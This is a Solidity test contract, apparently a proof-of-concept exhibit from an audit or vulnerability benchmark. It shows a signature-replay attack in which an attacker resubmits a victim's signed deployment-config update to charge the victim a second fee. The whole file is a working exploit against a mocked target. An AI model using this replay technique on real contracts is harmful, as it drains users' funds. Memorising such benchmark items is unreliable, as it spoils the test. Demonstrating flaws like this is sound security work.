// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_420_L08_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    bytes32 internal pid;
    bytes32 internal reqId;
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "serverURL";
    string internal constant UPDATED = "updatedConfig";
    string internal constant SIG_SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        _victimUpdate();
        _attackerReplay();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        pid = keccak256("project1");
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(pid, PROPOSAL, address(0), SERVER, address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);
    }

    function _victimUpdate() private {
        bytes memory sig = _sign();
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, UPDATED, sig);
    }

    function _attackerReplay() private {
        bytes memory sig = _sign();
        uint256 before = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, UPDATED, sig);
        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(before - afterBal, 100e18, "victim charged again");
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED, SIG_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        return abi.encodePacked(r, s, v);
    }
}
